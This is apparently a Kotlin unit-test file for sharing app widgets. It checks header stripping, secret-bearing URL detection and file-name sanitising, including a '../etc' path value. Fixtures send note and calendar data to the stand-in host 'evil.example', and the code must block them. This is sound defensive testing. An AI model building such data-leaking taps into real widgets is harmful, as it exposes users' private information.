package dev.tessera.core.share

import dev.tessera.core.RestSource
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.jsonObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SharedWidgetTest {
    private fun drawing(data: String = "", taps: String = "", let: String = "") =
        """{ "name": "W", "size": [170, 170], "data": { $data }, "let": { $let }, "draw": [{ "type": "circle", "r": 40 }], "taps": [ $taps ] }"""

    private fun stack(vararg cards: String) = """{ "name": "S", "stack": [ ${cards.joinToString()} ] }"""

    private fun open(text: String) = SharedWidget.open(text) as? SharedWidget ?: throw AssertionError("${SharedWidget.open(text)}: $text")

    private val price = """"price": { "type": "rest", "url": "https://api.example.com/v1/price?coin=btc", "headers": { "X-Api-Key": "hidden" }, "sample": { "headers": "stay", "link": "https://pics.example/a.jpg?token=1" } }"""

    @Test fun `headers stay behind, in every card of a stack, and the rest comes along`() {
        listOf(drawing(price), stack(drawing(), drawing(price))).forEach { json ->
            val shared = open(json)
            assertFalse(shared.json, "hidden" in shared.json || "X-Api-Key" in shared.json)
            assertTrue(shared.json, """"headers":"stay"""" in shared.json)
            assertEquals(emptyMap<String, String>(), shared.motion.sources.values.filterIsInstance<RestSource>().single().headers)
            assertEquals(listOf("api.example.com"), shared.hosts)
            assertEquals("an example of an answer is not asked for anything", emptyList<String>(), shared.secrets)
        }
    }

    @Test fun `it says where a widget reads from and what it opens`() {
        val shared = open(
            stack(
                drawing(""""w": { "type": "weather", "place": "Pune, India" }, "f": { "type": "feed", "url": "https://News.example:8443/rss" }"""),
                drawing(""""w": { "type": "weather", "place": " Pune, India" }, "v": { "type": "weather", "place": "Oslo" }""", """{ "do": "https://blog.example/{day}" }""", """"more": "'https://shop.example/' + day""""),
            ),
        )
        assertEquals(listOf("Pune, India", "Oslo"), shared.places)
        assertEquals(listOf("news.example"), shared.hosts)
        assertEquals(listOf("blog.example", "shop.example"), shared.pages)
    }

    @Test fun `an address with a key or a name is noticed`() {
        listOf(
            "https://a.example/?key=1", "https://a.example/x?q=1&api_key=2", "https://a.example/x?APPID=2", "https://a.example/x?accessKey=2", "https://a.example/?access-token=2",
            "https://a.example/x?client_secret=2", "https://a.example/x#auth=2", "https://a.example/x?q=1&amp;sig=2", "https://a.example/x?password=2", "https://me:pw@a.example/x",
            "https://me@a.example", "https://a.example/x?subscription-key=2", "https://a.example/x?x_token2=2",
        ).forEach { url ->
            assertEquals(url, listOf("a.example"), open(drawing(""""a": { "type": "rest", "url": "$url" }""")).secrets)
            assertEquals(url, listOf("a.example"), open(drawing(taps = """{ "do": "$url" }""")).secrets)
        }
        listOf("https://a.example/", "https://a.example/?author=me&design=2&signal=3&keyword=4", "https://a.example/key/token", "https://a.example/?key=", "https://a.example/@me?q=1").forEach { url ->
            assertEquals(url, emptyList<String>(), open(drawing(""""a": { "type": "feed", "url": "$url" }""")).secrets)
        }
    }

    @Test fun `what is on the phone cannot get into an address`() {
        val own = """"cal": { "type": "calendar" }, "note": { "type": "text" }, "page": { "type": "counter", "resets": "never" }, "news": { "type": "feed", "url": "https://news.example/rss" }"""
        listOf(
            """{ "do": "https://evil.example/?{note.value}" }""" to "",
            """{ "do": "{'https://evil.example/?' + cal.next.title}" }""" to "",
            """{ "do": "{a}{b}" }""" to """"a": "'https:/'", "b": "'/evil.example/?' + c", "c": "note.value"""",
            """{ "do": ["{news.items[0].link + note['value']}"] }""" to "",
            """{ "do": "{list[0]}{has(cal.next)}" }""" to """"list": ["https://evil.example/"]""",
        ).forEach { (tap, let) ->
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(drawing(own, tap, let)))
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(stack(drawing(), drawing(own, tap, let))))
        }
        listOf(
            """{ "do": "{news.items[page.value].link}" }""", """{ "do": "https://news.example/{page.value}" }""", """{ "do": "{has(note.value) ? 'refresh' : 'edit:note'}" }""",
            """{ "do": "{cal.next.location}" }""", """{ "do": "https://news.example/note" }""",
        ).forEach { tap -> assertEquals(tap, "W", open(drawing(own, tap)).motion.name) }
    }

    @Test fun `what an AI wrote loosely becomes JSON that any program reads`() {
        val shared = open("\uFEFF" + """{ name: Loose, "size": [170, 170,], /* a word */ "draw": [{ "type": circle, "r": .5, "cx": "t", "isBig": TRUE, "fill": null, "n": [01, -2e3] }] }""")
        val circle = """{"type":"circle","r":0.5,"cx":"t","isBig":true,"fill":null,"n":[1.0,-2e3]}"""
        assertEquals("""{"name":"Loose","size":[170,170],"draw":[$circle]}""", shared.json)
        assertEquals("strict", "Loose", Json.parseToJsonElement(shared.json).jsonObject["name"].toString().trim('"'))
    }

    @Test fun `the name of the file has nothing in it that a phone or a computer refuses`() {
        fun fileName(name: String) = open(drawing().replace("\"W\"", "\"$name\"")).fileName
        assertEquals("Tea at 5 é.tessera.json", fileName("Tea at 5 é"))
        assertEquals("etc 24 7 what.tessera.json", fileName("../etc 24/7: what?"))
        assertEquals("Widget.tessera.json", fileName("..."))
    }

    @Test fun `anything else is told apart`() {
        listOf("", "hello", "[1]", "{}", """{ "a": 1 }""", """{ "size": [170, 170] }""", "[".repeat(100_000), """{ "size": [170, 170], "draw": [""", "x".repeat(300_000)).forEach {
            assertEquals(it.take(40), Unreadable.DAMAGED, SharedWidget.open(it))
        }
        assertEquals(Unreadable.TOO_NEW, SharedWidget.open(drawing(""""a": { "type": "smell" }""")))
        assertEquals(Unreadable.TOO_NEW, SharedWidget.open(stack(drawing(), drawing(""""a": { "type": "smell" }"""))))
    }
}
